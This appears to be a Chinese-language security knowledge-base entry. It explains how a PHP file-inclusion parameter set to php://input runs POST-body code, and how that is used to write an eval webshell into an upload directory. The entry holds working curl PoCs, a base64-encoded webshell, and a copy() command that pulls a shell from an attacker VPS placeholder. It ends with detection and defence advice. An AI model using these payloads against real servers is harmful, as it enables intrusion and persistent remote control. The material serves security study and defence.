---
id: web-php-file-inclusion-input-wrapper-post-code-webshell
title: LFI page 参数 + php://input：POST 体被当作 PHP 代码执行并落盘 upload 可写目录 getshell
type: scenario
domain: web
path: web/php/file-inclusion
technique: lfi-php-input-wrapper-post-code-webshell
tags:
- php
- file-inclusion
- lfi
- php-input
- wrapper
- webshell
- allow-url-include
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V972
  verified_at: '2026-11-20T16:18:18+08:00'
  notes: 已对照原文与图 04/05/06 核对：page=php://input 包含 POST 体执行 phpinfo、目标 PHP 5.1.6、base64 落盘 upload/shell.php 与 copy 远程下载均与原文一致；本机 PHP 7.3 复测 allow_url_include=Off 时包含 php://input 失败、On 时成功，版本条件成立。未在原始目标环境复现。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-input-wrapper-post-code-webshell/
draft: false
kb_aliases:
- php://input 文件包含
- page=php://input
- 输入流伪协议 RCE
- LFI 写马 upload 目录
- PHP 输入流包含 getshell
---

## 一句话结论

当 `include($_GET['page'])` 一类参数直接包含用户输入且 PHP 允许 URL 风格包含时，把 page 设为 `php://input` 并在 POST 体里放 PHP 代码，请求体即被作为包含文件执行；把写文件语句放进 POST 体，即可把 webshell 落到有写权限的 upload 等目录。

## 原理

- `include/require` 把参数字符串当作路径打开，PHP 的包装器协议（`php://`、`data://` 等）同样可被包含。
- `php://input` 是只读的请求体流，包含它等价于包含一个内容为 POST body 的 PHP 文件，因此 POST 体中的 `<?php ... ?>` 会被解析执行。
- 能否使用取决于 PHP 对 URL 风格包含的限制：PHP 5.2+ 需要 `allow_url_include=On`；更早版本没有该开关（本例目标 PHP 5.1.6）可直接包含成功。`allow_url_fopen` 不影响 include 行为。
- 写 webshell 要选 upload 目录的原因：Web 当前目录通常对 www-data 无可写权限，而上传目录天然可写，落盘成功率高；落地后可直接被 Web 访问。

## 触发条件

- 存在形如 `index.php?page=about.php` 的包含参数，参数值未经白名单校验；
- URL 风格 include 被允许（`allow_url_include=On` 或老版本 PHP）；
- 需要落盘时，目标上存在可写且可通过 Web 访问的目录（upload、images 等）。

## 利用步骤

1. 点击页面导航，观察到 `page=about.php` 形式的包含参数，将其改为 `page=php://input`；
2. Burp Repeater 以 POST 提交 `<?php phpinfo();?>`，页面返回 PHP 信息，确认输入流被当作代码执行；
3. 写 webshell：POST 体执行系统命令，把 base64 解码后的 PHP 马写入 upload 目录：

```
<?php echo `echo PD9waHAgQGV2YWwoJF9QT1NUWydhJ10pPz4=|base64 -d > upload/shell.php`;?>
```

或者让目标机远程下载（本机/公网 VPS 起 HTTP 服务，1.txt 内容为 `<?php eval($_POST[1]);?>`）：

```
<?php copy("http://<vps>/1.txt","upload/shell.php");?>
```

4. 菜刀/蚁剑连接 `upload/shell.php`，若目标目录默认无执行权限需先 chmod。

## PoC

不落盘验证代码执行：

```
curl -s 'http://target/index.php?page=php://input' --data-binary '<?php echo `id`;?>'
```

落盘写马（等价于原文的 base64 解码落盘）：

```
curl -s 'http://target/index.php?page=php://input' --data-binary '<?php file_put_contents("upload/shell.php","<?php @eval($_POST[\"a\"]);?>");?>'
```

## 变体与关联

- `data://` 伪协议包含在 `allow_url_include` 开启时直接执行内联 PHP：见 web-php-file-inclusion-data-wrapper-short-tag-rce；
- URL 包含被禁时改用 `php://filter` 链在包含点写文件：见 web-php-file-inclusion-filter-chain-exec-write-webshell；
- 还可配合日志投毒包含（access log 写入 PHP 代码）绕过 URL 包含限制；
- 写马落盘后若 Web 容器不给执行权限（如属主/权限 644），需要 chmod 或改用可执行目录。

## 检测与防御

- 关闭 `allow_url_include`，包含参数使用固定模板名到路径的映射白名单，禁止直接拼接用户输入；
- upload 等可写目录禁止解析 PHP（Apache/Nginx 单独 location 关闭脚本执行）；
- WAF 与访问日志监控 `php://`、`data://`、`php://input` 关键字及 page 参数的异常取值；
- 限制 Web 用户对站点目录的写权限，部署文件完整性监控。
